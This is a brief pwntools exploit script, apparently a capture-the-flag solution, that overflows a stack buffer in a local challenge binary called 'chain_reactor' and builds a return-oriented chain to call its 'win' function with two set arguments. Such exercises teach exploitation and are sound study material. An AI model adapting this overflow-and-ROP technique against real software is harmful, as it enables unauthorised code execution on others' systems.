#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./chain_reactor', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis","--"]

p = process(elf.path)

#gdb.attach(p)

OFFSET_TO_RIP = 64+8

ret_gadget = 0x000000000040101a
pop_rdi = 0x000000000040121f
pop_rsi = 0x0000000000401221

p.recvuntil(b"activation codes: ")

payload = flat(
    b"A" * OFFSET_TO_RIP,
    p64(ret_gadget),
    p64(pop_rdi), p64(0xc0ffee),
    p64(pop_rsi), p64(0xbadc0de),
    p64(elf.sym["win"])
)

p.send(payload)

p.interactive()
